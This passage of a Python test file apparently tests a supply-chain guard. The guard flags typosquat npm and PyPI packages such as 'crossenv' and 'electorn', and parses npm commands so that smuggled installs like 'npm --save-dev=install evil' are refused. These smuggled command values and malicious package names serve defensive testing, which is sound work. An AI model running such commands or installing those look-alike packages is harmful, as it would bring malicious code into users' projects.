                                           ("npm", "crossenv", "cross-env"), ("npm", "lodahs", "lodash")])
def test_confusable_names_are_look_alikes(eco, name, like):
    assert kb.look_alike(eco, name) == like


def test_a_look_alike_holds_while_young_warns_when_its_age_is_unknown_and_is_silent_when_established():
    young = Lists(created={n: (NOW - timedelta(days=40)).isoformat() for n in ("reqeusts", "crossenv")})
    report = kb.check(_pkgs(("PyPI", "reqeusts"), ("npm", "crossenv")), send=young, now=NOW)
    assert sorted(f["like"] for f in report["findings"] if f["kind"] == "look_alike" and f["level"] == "hold") == \
        ["cross-env", "requests"]
    old = kb.check(_pkgs(("PyPI", "reqeusts")), send=Lists(), now=NOW)
    assert old["verdict"] == "pass"                                    # first release 2015: established
    unknown = kb.check(_pkgs(("PyPI", "reqeusts")), send=Lists(down=True), now=NOW)
    assert unknown["verdict"] == "warn" and [f["level"] for f in unknown["findings"] if f["kind"] == "look_alike"] == ["warn"]
    real = kb.check(_pkgs(("PyPI", "pyinstaller"), ("PyPI", "pytest-cov")), send=young, now=NOW)
    assert real["verdict"] == "pass"


def test_electorn_is_caught_by_the_malicious_list_not_the_look_alike_rule():
    assert kb.look_alike("npm", "electorn") == ""                      # electron is not on the shipped top-500 list
    rec = SimpleNamespace(build_id="b", known_bad_typed={})

    def send(method, url, body, cap):
        if url == kb.OSV_BATCH:
            return 200, json.dumps({"results": [{"vulns": [{"id": "MAL-2025-19413"}]}]}).encode()
        return 200, json.dumps({"time": {"created": "2015-01-01T00:00:00Z"}}).encode()
    assert "MAL-2025-19413" in kb.typed_refusal(None, rec, ["npm", "install", "electorn"], send=send)


def test_the_replay_reads_npms_command_as_npm_does(tmp_path):
    """D196: ``npm -p install run`` is an install (npm's ``-p`` is ``--parseable``); it had passed as the local ``run``."""
    replay = pins.Replay(tmp_path, None, True, tmp_path, dry=True)
    with pytest.raises(pins.PinsError):
        replay.steps(["npm", "-p", "install", "run"])
    assert replay.steps(["npm", "run", "build"]) == [["npm", "run", "build"]]
    with pytest.raises(pins.PinsError):
        replay.steps(["npm", "--save-dev=install", "evil"])
